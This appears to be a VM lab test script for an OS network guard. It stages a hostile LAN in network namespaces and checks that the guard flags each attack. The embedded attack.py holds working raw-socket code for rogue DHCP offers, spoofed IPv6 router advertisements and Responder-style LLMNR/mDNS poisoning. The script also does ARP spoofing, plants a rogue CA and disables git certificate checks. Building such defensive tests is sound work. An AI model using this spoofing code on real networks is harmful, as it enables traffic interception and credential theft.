#!/usr/bin/bash
# The network guard against a hostile network made here (spec-network.md, N17): a router in one network
# namespace, with dnsmasq and a web server that answers NetworkManager's connectivity check, and another
# machine on the same segment in a second one, which attacks. The VM's own connection is down meanwhile.
# - The honest pass: the fourth join of an honest network, its first name lookups and the guard's own canary
#   raise nothing.
# - One scenario a switch: another machine claims the router's address (NET_ROUTER), a second address server,
#   a new IPv6 router, a name-service poisoner (NET_POISON), a server that answers for names that do not
#   exist, a public name turning private (NET_ANSWERS), pushed routes with a VPN up (NET_ROUTES), an offered
#   proxy script and a proxy set on the account (NET_PROXY), an added authority (NET_TRUST), a check turned
#   off (NET_CHECKS), the clock stepped (CLOCK_JUMP).
# - What follows a finding: proof kept away from home, and no disconnect while NET_RESPONSE is ask.
# - `ame security network drill`, and nothing of it left.
# - Wi-Fi (NET_TWIN): radios of mac80211_hwsim, whose module the image does not carry: fetched from Fedora's
#   repository for this boot, and skipped where that cannot be done, when the look-alike and disconnect
#   detectors are covered only by the guard's replayed events (its cargo tests).
# NET_LOOKALIKE compares names with the sites in the Vault, which needs a Vault with a site in it: its own tests.
# The attacker's frames are made with python3 and arping; nothing of this reaches any network but the one here.
# vmlab-paths: apps/net-guard/* @sf/usr/libexec/amethystora-net* @sf/usr/libexec/amethystora-wifi @sf/usr/libexec/amethystora-security-reader.d/net-* @sf/usr/lib/amethystora/netconf/* @sf/usr/lib/amethystora/net-guard/* @sf/usr/lib/systemd/system/amethystora-net-guard*
source "$(dirname "$0")/lib.sh"

NS=vmlab-router
EVIL=vmlab-evil
DIR=/run/vmlab-hostile
WAN=vmlab-h
WG=vmlab-wg
NET=vmlab-hostile-net
WIFI=vmlab-wifi
ROUTER=10.66.0.1
ATTACKER=10.66.0.66
UID_TEST="$(id -u "${TEST_USER}")"
HANDOFF=/var/lib/amethystora/security/net-guard.jsonl
HISTORY=/var/log/amethystora-security-events.jsonl
ANCHOR=/etc/pki/ca-trust/source/anchors/vmlab-hostile.crt
EVIDENCE=/var/lib/amethystora/net-guard/evidence
config=/usr/libexec/amethystora-security-config
network=/usr/libexec/amethystora-network

if [[ ! -x /usr/libexec/amethystora-net-guard || ! -x "${network}" ]]; then
    skip "no network guard in this image"
    finish
fi
if ! wait_for 300 has_session; then
    skip "no session for ${TEST_USER} (10-account.sh)"
    finish
fi

# --- The networks --------------------------------------------------------------------------------------------

start_dnsmasq() {
    systemctl stop vmlab-hostile-dnsmasq.service 2>/dev/null
    systemd-run --quiet --unit=vmlab-hostile-dnsmasq --collect -p NetworkNamespacePath="/run/netns/${NS}" -- \
        "${DIR}/dnsmasq" --keep-in-foreground --user=root --group=root --conf-file=/dev/null --no-resolv --no-hosts \
        --dhcp-authoritative --bind-interfaces --interface=br0 --except-interface=lo --addn-hosts="${DIR}/hosts" \
        --log-queries --log-dhcp --log-facility="${DIR}/dnsmasq.log" --dhcp-leasefile="${DIR}/leases" \
        --dhcp-range=10.66.0.100,10.66.0.150,255.255.255.0,1h --dhcp-option=option:router,"${ROUTER}" \
        --dhcp-option=option:dns-server,"${ROUTER}" --enable-ra --dhcp-range=fd66::,ra-only \
        --address="/${CHECK_HOST}/203.0.113.10" "$@"
    wait_for 20 grep -q started "${DIR}/dnsmasq.log"
}

make_networks() {
    local config_text uri
    config_text="$(/usr/sbin/NetworkManager --print-config 2>/dev/null | sed -n '/^\[connectivity\]/,/^\[/p')"
    uri="$(sed -n 's/^uri=//p' <<<"${config_text}")"
    CHECK_HOST="${uri#*://}"
    CHECK_HOST="${CHECK_HOST%%/*}"
    mkdir -p "${DIR}"
    sed -n 's/^response=//p' <<<"${config_text}" >"${DIR}/response"
    [[ -s "${DIR}/response" ]] || echo "NetworkManager is online" >"${DIR}/response"
    install -m 0755 /usr/sbin/dnsmasq "${DIR}/dnsmasq" && chcon -t bin_t "${DIR}/dnsmasq"
    printf '203.0.113.20 rebind.vmlab-test.com\n' >"${DIR}/hosts"
    cat >"${DIR}/portal.py" <<'EOF'
import http.server

class Portal(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        body = open("/run/vmlab-hostile/response", "rb").read().strip()
        self.send_response(200)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *args):
        pass

http.server.ThreadingHTTPServer(("0.0.0.0", 80), Portal).serve_forever()
EOF
    # What the other machine sends
    cat >"${DIR}/attack.py" <<'EOF'
import os, socket, struct, sys, time

interface = "e0"
ip = socket.inet_aton
ME = "10.66.0.66"


def checksum(data):
    if len(data) % 2:
        data += b"\0"
    total = sum(struct.unpack("!%dH" % (len(data) // 2), data))
    while total >> 16:
        total = (total & 0xFFFF) + (total >> 16)
    return ~total & 0xFFFF


def offers():
    """Two address servers answering one exchange, the second handing out itself as the router. The exchange is the
    client's own, heard as it asks: an answer to any other is no certain thing"""
    wire = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0003))
    wire.bind((interface, 0))
    mac = wire.getsockname()[4]
    everyone = b"\xff" * 6
    wire.settimeout(60)
    while True:
        # A request (option 53, 3), past which the client takes no more offers and so keeps its real server
        heard = wire.recv(2048)
        if heard[12:14] == b"\x08\x00" and heard[23] == 17 and heard[34:38] == struct.pack("!HH", 68, 67):
            if bytes([53, 1, 3]) in heard[282:]:
                break
    xid = int.from_bytes(heard[46:50], "big")
    for server in ("10.66.0.1", ME):
        bootp = struct.pack("!BBBBIHH", 2, 1, 6, 0, xid, 0, 0x8000)
        bootp += bytes(4) + ip("10.66.0.177") + ip(server) + bytes(4)
        bootp += bytes.fromhex("02005e000099") + bytes(10 + 192) + bytes.fromhex("63825363")
        options = bytes([53, 1, 2])
        for code, value in ((54, ip(server)), (1, ip("255.255.255.0")), (3, ip(server)), (6, ip(server))):
            options += bytes([code, len(value)]) + value
        bootp += options + b"\xff"
        udp = struct.pack("!HHHH", 67, 68, 8 + len(bootp), 0) + bootp
        head = struct.pack("!BBHHHBBH", 0x45, 0, 20 + len(udp), 0, 0, 64, 17, 0) + ip(server) + b"\xff" * 4
        head = head[:10] + struct.pack("!H", checksum(head)) + head[12:]
        wire.send(everyone + mac + b"\x08\x00" + head + udp)
        time.sleep(0.5)


def advert():
    """A router advertisement from this machine, handing out itself as the name server"""
    wire = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
    wire.bind((interface, 0))
    mac = wire.getsockname()[4]
    source = bytes.fromhex("fe800000000000000000000000000066")
    everyone = socket.inet_pton(socket.AF_INET6, "ff02::1")
    body = struct.pack("!BBHBBHII", 134, 0, 0, 64, 0, 1800, 0, 0)
    body += bytes([1, 1]) + mac
    body += struct.pack("!BBHI", 25, 3, 0, 600) + socket.inet_pton(socket.AF_INET6, "fd66::66")
    pseudo = source + everyone + struct.pack("!I3xB", len(body), 58)
    body = body[:2] + struct.pack("!H", checksum(pseudo + body)) + body[4:]
    head = struct.pack("!IHBB", 0x60000000, len(body), 58, 255) + source + everyone
    for _ in range(3):
        wire.send(bytes.fromhex("333300000001") + mac + b"\x86\xdd" + head + body)
        time.sleep(1)


def poison():
    """Answers every name asked over LLMNR and mDNS with this machine, as Responder does"""
    import select

    sockets = []
    for group, port in (("224.0.0.252", 5355), ("224.0.0.251", 5353)):
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind(("0.0.0.0", port))
        s.setsockopt(socket.IPPROTO_IP, socket.IP_ADD_MEMBERSHIP, ip(group) + ip(ME))
        s.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_TTL, 255)
        sockets.append(s)
    while True:
        for s in select.select(sockets, [], [])[0]:
            query, sender = s.recvfrom(2048)
            if len(query) < 17 or query[2] & 0x80 or query[4:6] != b"\0\1":
                continue
            end = 12
            while end < len(query) and query[end]:
                end += query[end] + 1
            question = query[12:end + 5]
            answer = b"\xc0\x0c" + struct.pack("!HHIH", 1, 1, 30, 4) + ip(ME)
            s.sendto(query[:2] + b"\x80\x00\x00\x01\x00\x01\x00\x00\x00\x00" + question + answer, sender)


{"offers": offers, "advert": advert, "poison": poison}[sys.argv[1]]()
EOF
    ip netns add "${NS}"
    ip netns add "${EVIL}"
    ip -n "${NS}" link set lo up
    ip -n "${EVIL}" link set lo up
    # A switch in the router, which floods multicast as an ordinary one does
    ip -n "${NS}" link add br0 type bridge mcast_snooping 0 forward_delay 0 stp_state 0
    ip link add "${WAN}" type veth peer name p-host netns "${NS}"
    ip -n "${EVIL}" link add e0 type veth peer name p-evil netns "${NS}"
    for port in p-host p-evil; do
        ip -n "${NS}" link set "${port}" master br0
        ip -n "${NS}" link set "${port}" up
    done
    ip -n "${NS}" addr add "${ROUTER}/24" dev br0
    ip -n "${NS}" addr add fd66::1/64 dev br0
    ip -n "${NS}" addr add 203.0.113.10/32 dev lo
    ip -n "${NS}" addr add 203.0.113.20/32 dev lo
    ip -n "${NS}" link set br0 up
    ip -n "${EVIL}" addr add "${ATTACKER}/24" dev e0
    ip -n "${EVIL}" link set e0 up
    : >"${DIR}/dnsmasq.log"
    start_dnsmasq
    systemd-run --quiet --unit=vmlab-hostile-portal --collect -p NetworkNamespacePath="/run/netns/${NS}" -- \
        python3 "${DIR}/portal.py"
    # NetworkManager leaves veth devices to whoever made them: this one is the network
    wait_for 30 nmcli -t device show "${WAN}"
    nmcli device set "${WAN}" managed yes
    nmcli device set "${WAN}" autoconnect no
    nmcli connection add type ethernet ifname "${WAN}" con-name "${NET}" autoconnect no \
        connection.zone amethystora-away >/dev/null
}

cleanup() {
    "${network}" guard off >/dev/null 2>&1
    nmcli connection delete "${NET}" "${WG}" "${WIFI}" >/dev/null 2>&1
    systemctl stop vmlab-hostile-dnsmasq.service vmlab-hostile-portal.service vmlab-poison.service vmlab-ap.service 2>/dev/null
    ip netns delete "${NS}" 2>/dev/null
    ip netns delete "${EVIL}" 2>/dev/null
    modprobe -r mac80211_hwsim 2>/dev/null
    rm -f "${ANCHOR}" && update-ca-trust >/dev/null 2>&1
    as_user 'git config --global --unset http.sslVerify' >/dev/null 2>&1
    in_session 'gsettings reset org.gnome.system.proxy mode; gsettings reset org.gnome.system.proxy autoconfig-url' >/dev/null 2>&1
    [[ -n "${MAIN:-}" ]] && nmcli device connect "${MAIN}" >/dev/null 2>&1
    rm -rf "${DIR}"
}

connectivity() { nmcli -t networking connectivity check >/dev/null 2>&1; nmcli -t -f CONNECTIVITY general 2>/dev/null; }
online() { [[ "$(connectivity)" == full ]]; }
# join: the hostile network left and joined again, then the guard's time to read it (it waits for the router's address)
join() {
    nmcli connection down "${NET}" >/dev/null 2>&1
    sleep 2
    nmcli --wait 60 connection up "${NET}" >/dev/null 2>&1 || return 1
    JOINED="$(date +%s)"
    wait_for 60 online
    sleep 8
}
# Everything the guard handed over since $1, whether the watcher has taken it since or not
findings() {
    {
        jq -c --argjson since "$1" 'select((.time | type == "number") and .time >= $since)' "${HANDOFF}"
        tail -n "+$((HISTORY_AT + 1))" "${HISTORY}"
    } 2>/dev/null | jq -c 'select((.key // "") | test("^(net-|clock-jump)"))' 2>/dev/null
}
# heard SECONDS KEY WORDS: the level of the first finding of KEY whose text holds WORDS since SINCE, waited for
heard() {
    local waited level
    for ((waited = 0; waited < $1; waited++)); do
        level="$(findings "${SINCE}" | jq -r --arg key "$2" --arg words "$3" \
            'select(.key == $key and (.text | contains($words))) | .level' | head -n 1)"
        [[ -n "${level}" ]] && { echo "${level}"; return 0; }
        sleep 1
    done
    return 1
}
# A scenario starts: what is heard is from here on
since() {
    SINCE="$(date +%s)"
    HISTORY_AT="$(wc -l <"${HISTORY}" 2>/dev/null || echo 0)"
}
# speaks WHAT SECONDS KEY WORDS [LEVEL]
speaks() {
    local level
    if level="$(heard "$2" "$3" "$4")" && [[ -z "${5:-}" || "${level}" == "$5" ]]; then
        echo "# NET $3 ${level} after $(($(date +%s) - SINCE))s"
        ok "$1 ($3, ${level})"
    else
        not_ok "$1: $3 ${5:-} not said${level:+ (said as ${level})}" "$(findings "${SINCE}")" \
            "$(journalctl -b -u amethystora-net-guard.service -n 20 --no-pager -o cat 2>&1)"
    fi
}

MAIN="$(nmcli -t -f DEVICE,TYPE,STATE device | awk -F: '$2 == "ethernet" && $3 == "connected" {print $1; exit}')"
if [[ -z "${MAIN}" ]]; then
    not_ok "no wired connection to start from" "$(nmcli device 2>&1)"
    finish
fi
cleanup
mkdir -p "${DIR}"

# --- As the image ships --------------------------------------------------------------------------------------
for key in NET_TWIN NET_DEAUTH NET_ROUTER NET_POISON NET_ANSWERS NET_ROUTES NET_PROXY CLOCK_JUMP; do
    [[ "$("${config}" "${key}")" == off ]] || not_ok "${key} is not off as the image ships"
done
systemctl is-active --quiet amethystora-net-guard.service &&
    not_ok "the guard runs with every switch off" || ok "the guard does not run while every switch is off"

# The watcher reads the network's findings and the account's and machine's network settings
security_on WATCHER >/dev/null
check "ame security network guard on" "${network}" guard on
check "the guard runs" wait_for 30 systemctl is-active --quiet amethystora-net-guard.service
"${network}" forget <<<all >/dev/null 2>&1
STARTED="$(date +%s)"
since
nmcli device disconnect "${MAIN}" >/dev/null 2>&1
make_networks

# --- The honest network --------------------------------------------------------------------------------------
# Three joins to learn it, so that what follows is said aloud
joins=0
for _ in 1 2 3; do join && joins=$((joins + 1)); done
if [[ "${joins}" != 3 ]]; then
    not_ok "the network made here did not connect" "$(nmcli device show "${WAN}" 2>&1 | head -n 20)" "$(tail -n 20 "${DIR}/dnsmasq.log")"
    cleanup
    finish
fi
ok "a network made here: DHCP, router advertisements, names and the connectivity check"
systemctl start amethystora-security-watch.service
since
join
resolvectl query --cache=no rebind.vmlab-test.com >/dev/null 2>&1
# The guard's own canary is asked 20 to 60 seconds after a join
sleep 75
systemctl start amethystora-security-watch.service
honest="$(findings "${SINCE}")"
[[ -z "${honest}" ]] && ok "the honest network raised nothing" || not_ok "the honest network raised a finding" "${honest}"

# --- The router and the address server -----------------------------------------------------------------------
since
ping -c 1 -W 1 "${ROUTER}" >/dev/null 2>&1
ip -n "${EVIL}" addr add "${ROUTER}/32" dev e0
ip netns exec "${EVIL}" arping -U -c 2 -I e0 "${ROUTER}" >/dev/null 2>&1
ip netns exec "${NS}" arping -U -c 2 -I br0 "${ROUTER}" >/dev/null 2>&1
speaks "another machine claims the router's address" 45 net-router "router of" critical
ip -n "${EVIL}" addr del "${ROUTER}/32" dev e0
ip netns exec "${NS}" arping -U -c 2 -I br0 "${ROUTER}" >/dev/null 2>&1

since
ip netns exec "${EVIL}" python3 "${DIR}/attack.py" offers &
offers=$!
sleep 1
join
wait "${offers}"
speaks "a second address server, which hands out another router" 20 net-router "address server" critical
[[ "$(nmcli -t -f GENERAL.STATE connection show "${NET}" 2>/dev/null)" == *activated* ]] &&
    ok "NET_RESPONSE ask: a critical finding does not disconnect by itself" ||
    not_ok "the connection was taken down" "$(nmcli device)"
if compgen -G "${EVIDENCE}/*.pcapng" >/dev/null; then
    ok "proof is kept, away from home"
else
    not_ok "no proof was kept" "$(ls -la "${EVIDENCE}" 2>&1)"
fi

# A router heard in a session's first two minutes is part of the network
left=$((JOINED + 130 - $(date +%s)))
((left <= 0)) || sleep "${left}"
since
ip netns exec "${EVIL}" python3 "${DIR}/attack.py" advert
speaks "a new IPv6 router that hands out name servers" 20 net-router "IPv6 router"

# --- Names ---------------------------------------------------------------------------------------------------
since
systemd-run --quiet --unit=vmlab-poison --collect -p NetworkNamespacePath="/run/netns/${EVIL}" -- \
    python3 "${DIR}/attack.py" poison
join
speaks "a machine that answers for a name that cannot exist" 100 net-poison ""
systemctl stop vmlab-poison.service

start_dnsmasq --address="/#/${ROUTER}"
since
join
speaks "a name server that answers for names that do not exist" 40 net-answers "names that do not exist"

start_dnsmasq
join
since
resolvectl query --cache=no rebind.vmlab-test.com >/dev/null 2>&1
printf '10.66.0.5 rebind.vmlab-test.com\n' >"${DIR}/hosts"
systemctl kill --signal=HUP vmlab-hostile-dnsmasq.service
sleep 2
resolvectl flush-caches
resolvectl query --cache=no rebind.vmlab-test.com >/dev/null 2>&1
speaks "a public name that turns to an address inside the network" 30 net-answers "inside your network"

# --- Routes and proxies --------------------------------------------------------------------------------------
if command -v wg >/dev/null &&
    nmcli connection add type wireguard ifname "${WG}" con-name "${WG}" ipv4.method manual ipv4.addresses 10.77.0.2/32 \
        ipv6.method disabled wireguard.private-key "$(wg genkey)" >/dev/null; then
    nmcli connection up "${WG}" >/dev/null 2>&1
    start_dnsmasq --dhcp-option="121,0.0.0.0/0,${ROUTER},203.0.113.128/25,${ROUTER}"
    since
    join
    speaks "a route pushed past a VPN" 40 net-routes "pushed a route" critical
    nmcli connection delete "${WG}" >/dev/null 2>&1
else
    skip "no WireGuard link could be made for the VPN"
fi

start_dnsmasq --dhcp-option="252,http://${ATTACKER}/wpad.dat"
join
if [[ -x /usr/libexec/amethystora-network-check ]]; then
    out="$(in_session "ame security network check" 2>&1)"
    grep -q "proxy script" <<<"${out}" && ok "ame security network check names the proxy script the network offers" ||
        not_ok "the offered proxy script is not named" "${out}"
else
    skip "no ame security network check in this image"
fi
# --- What the watcher reads: the account's proxy, and what the machine itself trusts ----------------------------
# One pass before and one after all three: a full pass takes minutes on a busy machine
READERS=/usr/libexec/amethystora-security-reader.d
[[ -x "${READERS}/net-proxy" ]] || skip "no proxy reader in this image"
[[ -x "${READERS}/net-trust" ]] || skip "no trust reader in this image"
[[ -x "${READERS}/net-checks" ]] || skip "no certificate-check reader in this image"
systemctl start amethystora-security-watch.service
since
in_session "gsettings set org.gnome.system.proxy autoconfig-url http://${ATTACKER}/wpad.dat
    gsettings set org.gnome.system.proxy mode auto"
openssl req -x509 -newkey rsa:2048 -nodes -days 2 -subj "/CN=vmlab hostile CA" \
    -addext basicConstraints=critical,CA:TRUE -keyout "${DIR}/ca.key" -out "${ANCHOR}" 2>/dev/null
update-ca-trust
as_user 'git config --global http.sslVerify false'
systemctl start amethystora-security-watch.service
[[ -x "${READERS}/net-proxy" ]] && speaks "a proxy set on the account" 30 net-proxy ""
[[ -x "${READERS}/net-trust" ]] && speaks "an added certificate authority" 30 net-trust ""
[[ -x "${READERS}/net-checks" ]] && speaks "a tool told to skip certificate checks" 30 net-checks ""
in_session 'gsettings reset org.gnome.system.proxy mode; gsettings reset org.gnome.system.proxy autoconfig-url'
rm -f "${ANCHOR}"
update-ca-trust
as_user 'git config --global --unset http.sslVerify'

# --- The drill, as a person runs it --------------------------------------------------------------------------
start_dnsmasq
join
out="$(in_terminal 600 '[Pp]assword' "${TEST_USER}"$'\r' -- runuser -u "${TEST_USER}" -- \
    env XDG_RUNTIME_DIR="/run/user/${UID_TEST}" DBUS_SESSION_BUS_ADDRESS="unix:path=/run/user/${UID_TEST}/bus" \
    systemd-run --user --pty --wait --quiet --collect -- /usr/bin/bash -lc "ame security network drill")"
status=$?
grep "spoke after\|SILENT" <<<"${out}" | sed 's/^/# drill /'
if [[ "${status}" == 0 && "$(grep -c 'spoke after' <<<"${out}")" == 3 ]]; then
    ok "ame security network drill: its three alarms spoke"
else
    not_ok "ame security network drill (exit ${status})" "$(tail -n 25 <<<"${out}")" \
        "$(ausearch -m avc -ts recent 2>/dev/null | tail -n 10)"
fi
if ! ip link show amdrill0 >/dev/null 2>&1 && ! ip netns list | grep -qw amethystora-drill &&
    [[ ! -e /run/amethystora-net-guard/drill/amdrill0 ]] && ! nmcli -t -f NAME connection show | grep -qx "Practice network"; then
    ok "the drill left no link, namespace, connection or mark"
else
    not_ok "the drill left something behind" "$(ip -o link)" "$(nmcli -t -f NAME connection show)"
fi

# --- The clock -----------------------------------------------------------------------------------------------
# Last of the wired ones: certificates and leases go by it
since
date -s '+2 days' >/dev/null
speaks "the clock stepped forward two days" 20 clock-jump "forward"
date -s '-2 days' >/dev/null

# --- Wi-Fi ----------------------------------------------------------------------------------------------------
# The simulated radios' module: in the image, or fetched for this boot from Fedora's repository
radios() {
    local release module
    modprobe mac80211_hwsim radios=2 2>/dev/null && return 0
    release="$(uname -r)"
    mkdir -p "${DIR}/modules"
    (cd "${DIR}/modules" && timeout 300 dnf download -q "kernel-modules-internal-${release}" >/dev/null 2>&1 &&
        rpm2cpio ./*.rpm | cpio -idm --quiet) || return 1
    module="$(find "${DIR}/modules" -name 'mac80211_hwsim.ko*' | head -n 1)"
    [[ -n "${module}" ]] || return 1
    modprobe mac80211 2>/dev/null
    insmod "${module}" radios=2
}
# access_point PMF: an access point of the lab's name in the router's namespace, with protected management frames
# as $1 says (0 none, 2 required)
access_point() {
    systemctl stop vmlab-ap.service 2>/dev/null
    printf 'network={\n ssid="%s"\n mode=2\n frequency=2412\n key_mgmt=WPA-PSK%s\n proto=RSN\n psk="vmlab-password"\n ieee80211w=%s\n}\n' \
        "${WIFI}" "$([[ "$1" == 2 ]] && echo -n ' WPA-PSK-SHA256')" "$1" >"${DIR}/ap.conf"
    systemd-run --quiet --unit=vmlab-ap --collect -p NetworkNamespacePath="/run/netns/${NS}" -- \
        wpa_supplicant -i "${AP_IF}" -c "${DIR}/ap.conf"
    sleep 3
}
wifi_join() {
    nmcli connection down "${WIFI}" >/dev/null 2>&1
    sleep 3
    nmcli device wifi rescan >/dev/null 2>&1
    sleep 3
    nmcli --wait 40 connection up "${WIFI}" >/dev/null 2>&1
    sleep 10
}
if radios && sleep 3 && mapfile -t WLANS < <(for d in /sys/class/net/*/phy80211; do d="${d%/phy80211}"; echo "${d##*/}"; done) &&
    [[ ${#WLANS[@]} -ge 2 ]]; then
    AP_IF="${WLANS[1]}"
    iw phy "$(cat "/sys/class/net/${AP_IF}/phy80211/name")" set netns name "${NS}"
    ip -n "${NS}" link set "${AP_IF}" up
    ip -n "${NS}" addr add 10.67.0.1/24 dev "${AP_IF}" 2>/dev/null
    systemctl stop vmlab-hostile-dnsmasq.service
    nmcli connection down "${NET}" >/dev/null 2>&1
    # An address for the client without a second DHCP server: the look-alike test is about the access point
    nmcli connection add type wifi ifname "${WLANS[0]}" con-name "${WIFI}" ssid "${WIFI}" autoconnect no \
        wifi-sec.key-mgmt wpa-psk wifi-sec.psk vmlab-password ipv4.method manual ipv4.addresses 10.67.0.2/24 \
        ipv4.gateway 10.67.0.1 ipv6.method disabled connection.zone amethystora-away >/dev/null
    access_point 2
    for _ in 1 2 3 4; do wifi_join; done
    if [[ "$(nmcli -t -f GENERAL.STATE connection show "${WIFI}" 2>/dev/null)" == *activated* ]]; then
        access_point 0
        since
        wifi_join
        speaks "the same name with less protection than before" 30 net-twin "less protection" critical
    else
        not_ok "the simulated access point was not joined" "$(nmcli device)" "$(journalctl -u vmlab-ap.service -n 20 --no-pager -o cat)"
    fi
else
    skip "no simulated radios (mac80211_hwsim is in kernel-modules-internal, which could not be fetched): NET_TWIN and NET_DEAUTH are covered by the guard's replayed events only"
fi
skip "NET_DEAUTH: forged disconnects need a radio that injects frames, which the image has no tool for: the guard's replayed events"

# --- What was looked up and which networks were joined -------------------------------------------------------
# The canary: the name of the network and the name looked up on it are in no log of this image's, and forgetting the
# network takes its name out of the events. NetworkManager's and resolved's own logs are theirs.
logged="$({
    journalctl --since "@${STARTED}" --no-pager -o cat -u 'amethystora-*'
    journalctl --since "@${STARTED}" --no-pager -o cat _COMM=sudo
} 2>/dev/null)"
if ! grep -qF -e "${NET}" -e "rebind.vmlab-test.com" <<<"${logged}"; then
    ok "neither the network's name nor a looked-up name is in the journal"
else
    not_ok "a name reached the journal" "$(grep -F -e "${NET}" -e "rebind.vmlab-test.com" <<<"${logged}" | head -n 5)"
fi
kept=("${HISTORY}" /var/lib/amethystora/security/events.json /var/log/amethystora-security-events.new)
if ! grep -sqF "rebind.vmlab-test.com" "${kept[@]}" "${HANDOFF}"; then
    ok "a looked-up name is in no event"
else
    not_ok "a looked-up name is kept" "$(grep -sF "rebind.vmlab-test.com" "${kept[@]}" "${HANDOFF}" | head -n 3)"
fi
if grep -sqF "${NET}" "${HISTORY}" && printf '%s\n' "${NET}" | "${network}" forget >/dev/null &&
    ! grep -sqF "${NET}" "${kept[@]}" "${HANDOFF}"; then
    ok "forgetting the network takes its name out of the events"
else
    not_ok "the forgotten network is still named" "$(grep -sF "${NET}" "${kept[@]}" "${HANDOFF}" | head -n 3)"
fi

cleanup
check "the VM's own connection is back" wait_for 90 online
finish
